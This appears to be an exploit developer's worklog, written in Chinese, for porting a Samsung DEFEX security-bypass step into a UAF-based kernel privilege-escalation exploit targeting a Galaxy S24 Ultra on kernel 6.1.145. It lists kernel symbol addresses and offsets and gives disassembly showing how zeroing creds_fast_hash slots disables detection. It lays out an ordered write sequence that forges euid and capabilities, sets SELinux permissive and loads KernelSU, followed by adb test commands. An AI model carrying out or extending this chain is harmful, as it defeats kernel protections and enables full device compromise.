# 从酷安 cve-2026 (df.root99491 v3.24) 移植 DEFEX 清除到 S24U 6.1.145

> 生成：2026-12-15 02:0x。全程离线逆向，未对手机执行 exploit。
> 目标机：SM-S9280 / e3q / Android 16 / kernel `6.1.145-android14-11-3254743-abS9280ZCS6DZK2`

## ⚠ 02:15 重大方向修正（全网普查 + 拿到同内核三星实现后）

**本文档下文基于"写 live cred + 事后清 DEFEX"的路线，现已判定为治标、非正解。**
全网普查后拿到两个权威参照，结论变了：

1. `ref_a55`（minhmc2007/CVE-2026-99491-My-A55，Galaxy A55 / **6.1.162 GKI**，
    cred/input_dev 偏移与我们 **逐字段一致**）和 `ref_s25_gsmchen`（S25+ 6.6.127）
   **都是写 `bprm->cred`（exec 窗口、commit 之前），不是 live cred。**
   A55 exp.c:5092 注释原文：`These writes land in bprm->cred before commit_creds()
   copies it into cred_jar_ro`。DEFEX hash 是在 cred **安装时**算的；写已安装的 live cred
   必被检出回滚 —— 这才是反复重启的根因，清 hash 只是补救。
2. A55 同样清 `creds_fast_hash + slide + pid*8`（`pid<=32768`），
   与本文档反汇编结论逐字一致 —— **hash 清零这步是对的，但时机/对象错了**。
3. 稳定性差距：A55 用 uinput 链写（uchain_re，grab 指向 anchor），
   每次写只改 anchor outq + 注入 evdev 事件，不重造 UAF 窗口；我们每写一次重 spray 一轮。

**新方向优先级**：先用 A55 的 bprm 窗口 + hash 清零思路重排 EXP（写 commit 前的 cred），
再考虑 uchain 稳定性升级。下文的站点表/反汇编铁证仍然有效，仅"时机与对象"需改。
**未对手机执行任何操作。**

## 0. 为什么必须移植这一步

我们现有 `port/exp_dzk2_sw.c` 的九阶段链已经证死：
UAF 可达 → reclaim 命中 → 8 字节写可靠 → KASLR slide 准确。
**但每次写 euid=0 后被回滚 / 整机重启。** 根因是三星 DEFEX：

- `task_defex_check_creds()` 在 cred 切换时查 `creds_fast_hash[pid]`，
  发现存的旧 uid 与 forged uid 不一致 → 判违规 → 上报 / SIGKILL / 重启看门狗。
- KDP 的 `prepare_ro_creds` 路径还会把 cred 换成 RO 副本，直接写活 cred 事倍功半。

酷安那个 app（`s9380_poc`）的成功链，从二进制字符串日志里挖出的关键增量就是**先拆 DEFEX**：
```
[ch] pre-window: destroy + control + kdp     ← 预埋控制写
[ch] try %d: victim frozen                    ← fork + 冻结 victim
[ac] victim=%d all prepare_creds records      ← tracefs 定位 cred
[ro] store euid fixed verified                ← 写 euid=0 (cred+0x10, fixed word)
[ut] creds_fast_hash[%d]=0 @%#llx             ← ★清 DEFEX hash[pid]
[rw] defex features zeroed                    ← ★清 DEFEX features
[rw] kill victim; cred=%#llx                  ← 写完杀 victim
[ch] selinux permissive / kptr zero            ← SELinux + kptr
eff=0005000e0005000e                          ← caps 双写
[ksu] late-load → insmod ksu_boot.ko           ← KSU 收尾
```
app 硬编码 `SM-S9380Z / 6.6.98 / S9380ZCSFCZL1`，偏移全不对，**不能直接跑**；
但方法论可整段搬，且我们的写原语/站点已经全部对齐。

## 1. 6.1.145 DZK2 站点表（静态 link-time，运行时 + slide）

slide 来源与现有 EXP 一致：`slide = g_cred_site_full - CRED_SITE_LINK(0xffffffc0080e5158)`。

| 符号 / 字段 | 静态地址 / 偏移 | 来源 | 用途 |
|---|---|---|---|
| `creds_fast_hash` | `0xffffffc00a5a5c90` | kallsyms `b`（与 ref98260 定标逐字一致）| DEFEX 按 pid 索引的 cred 快照；清 `hash[pid*8]=0` |
| `global_features_status` | `0xffffffc00976dbcc` | 本次反汇编 `defex_init_features` 得到（`adrp 0x976d000 + 0xbcc`） | DEFEX feature bit；清零关闭检测 |
| `rules_primary_data` | `0xffffffc00976dbd0` | kallsyms 邻域 | 写 8 字节零会连带清它的低 4 字节（=禁用规则匹配，符合 app 效果）|
| `cred.securebits` | `+0x24` | BTF | 清 SECURE_NOROOT/euid 锁定 |
| `cred.euid/sgid` | `+0x10` | BTF | fixed word 写这里 → euid=0 |
| `cred.cap_*` | `+0x36/+0x3a/+0x3e` | BTF | caps 三连错位双写 |
| `kdp_enable` | `0xffffffc0097b0f18` | kallsyms `D` | KDP 主开关 |
| `prepare_ro_creds` | `0xffffffc008d9d158` | kallsyms `T` | KDP RO cred 分配点 |
| `selinux_state` | `0xffffffc00a521588` | kallsyms `B` | 我们不用（走 avc_node，避免碰 initialized）|
| `kptr_restrict` | `0xffffffc00a24d2b8` | kallsyms `D` | 清零读 /proc/kallsyms |

**注意**：`creds_fast_hash` 是 `b`(bss) 段，运行时可写；`global_features_status` 在 `.data`，可写。
二者静态地址在 DZJ3/DZK2 完全一致（mrlihx 定标文档已逐字比对 `.data` 段）。

### 反汇编证据（defex_init_features @ 0xffffffc008712d8c）
```asm
adrp  x8, #0xffffffc00976d000
mov   w10, #0x141
movk  w10, #4, lsl #16        ; w10 = 0x00040141 (features mask)
ldr   w9, [x8, #0xbcc]         ; load global_features_status
orr   w9, w9, w10
str   w9, [x8, #0xbcc]         ; OR 打开 feature bits
ret
; defex_get_features 读同一地址 [x8,#0xbcc] → 确证 0xffffffc00976dbcc
```

## 2. 写原语约束（必须遵守）

固定 8 字节字只有两种：
- **fixed word** `05 00 0e 00 00 00 00 00` = `0x00000000000e0005`（EV_SW 触发）
- **zero word** 全 0（SYN 触发，`direct_uaf_write_syn`）

清除类写全部用 zero word；euid/caps 用 fixed word。
每次写是独立 UAF 会话（`direct_uaf_write[_syn]` 内部 open/create/destroy/spray/fire/close），
所以可连续多次调用，彼此不依赖。

## 3. 移植后的写序列（插入点）— 2026-12-15 修正顺序

**关键修正**：原方案把清除放在 euid oracle 之后是错的——oracle 的错位写
(`cand+0x10`) 已经把 euid 改成 0，此时 DEFEX 检测早已触发，清除成了马后炮。
酷安 app 日志顺序是 `清 hash → 清 features → 写 euid → kill victim`。
已按此重排代码，并用反汇编确认了 hash 索引算法。

### 反汇编铁证：hash 索引 = pid*8，槽存指针，NULL 即放行

`task_defex_enforce` 系列中 6 处访问 `creds_fast_hash` 页（`0xffffffc00a5a5000`），
以 `0xffffffc008715288` 为例：

```asm
adrp  x8, #0xffffffc00a5a5000
add   x8, x8, #0xc90            ; base = 0xffffffc00a5a5c90 = creds_fast_hash
cmp   w25, #8, lsl #12          ; pid <= 32768 ?
b.hi  <hash-table 路径>          ; 大于走另一张哈希表 0xa565000
add   x8, x8, x25, lsl #3       ; 索引 = pid << 3 = pid*8   ← 我们代码一致
ldr   x8, [x8]                  ; 槽里存的是指针
cbnz  x8, <深度检查>             ; 非空 → 比对旧 cred
b     0xffffffc0087152fc        ; 空 → mov w23,wzr (no-violation 放行)
```

结论：`creds_fast_hash + pid*8` 写 8 字节零 → 槽变 NULL → 检测直接走放行分支。
victim pid 必然 < 32768，走直接数组路径。**这一步的算法与地址现已完全确认。**

### 修正后的写序列（代码已实装）

```
slide 就绪(2211) → child/R 就绪(2190-91)
步骤 B  [zero]  write CREDS_FAST_HASH_STATIC + slide + child*8
                                         → creds_fast_hash[victim]=0   ← 前移
步骤 C  [zero]  write DEFEX_FEATURES_STATIC + slide
                                         → global_features_status=0    ← 前移
步骤 A  [fixed] euid/caps oracle（建议 CAPS_ORACLE=1：只写 cap_effective，
                                  不碰 uid/euid，避免 "uid 0 without setuid" 守卫）
步骤 D  [zero]  write live_R+0x24       → securebits=0 (SECURE_NOROOT off)
步骤 E  现有 caps 三连（R+0x36/0x3a/0x3e）
步骤 F  现有 AVC permissive + kptr 清零
步骤 G  现有 KSU late-load / insmod
```

B/C 不依赖哪个 cred 候选胜出（hash 用 `child` pid、features 是全局地址），
所以在 oracle 前用 trace 推导的 R 发写是安全的。D 依赖最终 live R，故留在 oracle 后。
`victim_pid` = fork 出的 wait child pid = `child`（第 2191 行）。
`task_defex_check_creds()` 查当前 task 的 pid 槽，必须与被改 cred 的进程一致。

**上机判据必须带 `DEFEX_BYPASS=1`，且强烈建议同时 `CAPS_ORACLE=1`。**

## 4. 风险控制（铁律）

1. **判据必须在非 root 上下文验证**：当前 `id` 显示 `uid=2000(shell)`，满足。
   `SELF_TARGET` 已硬性拒绝 root；DEFEX 分支也继承这条。
2. **DEFEX 清除默认关闭**，只有设 `DEFEX_BYPASS=1` 才执行；不设则走原链，可用于对照。
3. 每步写后尽量回读验证：
   - `creds_fast_hash[pid]` 用户态读不到（内核 bss），只能在下一轮 euid oracle 里间接看是否还被回滚。
   - `securebits` 可子进程 `prctl(PR_GET_SECUREBITS)` 回读。
   - `global_features_status` 用户态不可读，靠后续是否还重启来判定。
4. **分步停点**：新增 `STOP_AFTER_DEFEX` —— 三步清除做完就停，先确认不重启，
   再往下走 caps/AVC/KSU。避免一次打全套又重启、无法定位是哪步炸的。
5. permissive 窗口要短：只在 KSU `finit_module` 期间开，看到 `kernelsu` 立刻恢复 enforcing
   （app 的 postroot.sh 与 Shiho 手册都强调长窗口触发厂商看门狗重启）。

## 5. 上机验证清单（按顺序，每步隔一次重启回基线）

```
# 基线
adb shell getprop ro.build.id                  # = S9280ZCS6DZK2
adb shell uname -r                             # = 6.1.145-...-DZK2
adb shell id                                   # = uid=2000(shell), 不能是 root
cat /sys/fs/selinux/enforce                    # = 1

# 步骤 0：写原语自校验（零风险）
SELF_TARGET=1 CALIB_UTS=1 ./exp_dzk2_sw --cpu 4   # uname -n 首字节应变 05

# 步骤 1：只做 DEFEX 三步清除 + euid，停下看是否还回滚/重启
DEFEX_BYPASS=1 STOP_AFTER_DEFEX=1 ./exp_dzk2_sw --cpu 4
# 观察：子进程 geteuid() 是否保持 0；手机是否 60s 内不重启

# 步骤 2：加 caps
DEFEX_BYPASS=1 STOP_AFTER_CAPS=1 ./exp_dzk2_sw --cpu 4

# 步骤 3：加 AVC
DEFEX_BYPASS=1 STOP_AFTER_AVC=1 ./exp_dzk2_sw --cpu 4

# 步骤 4：全套 + KSU
DEFEX_BYPASS=1 ./exp_dzk2_sw --cpu 4
# 成功判据：grep kernelsu /proc/modules；su -c id；enforce 回到 1
```

任一步重启 → 立即停，抓 `/data/local/tmp/pstore/` 和 dmesg，不要连着重试。

## 6. 已排除的死路（别再试）

- 直接跑酷安 APK 的 `s9380_poc`：硬编码 S9380/6.6.98，必 panic。
- 写真实 `euid=0` 而不清 hash：DEFEX 回滚（已证）。
- 写 `selinux_state-6/7`：碰 `initialized` / `sel_netport_hash`，system_server 死（Shiho 手册明确）。
- `MAXV=1` 走 `input_pass_values`：fake dev `h_list` 全 0 必崩。

## 7. 状态

- [x] APK 逆向、站点表、写序列、邻域安全性确认
- [x] EXP 插入点确定（R=live 之后、caps 之前）
- [ ] EXP 代码实装 `DEFEX_BYPASS` 分支
- [ ] 编译验证
- [ ] 上机（需用户明确授权，不自动执行）
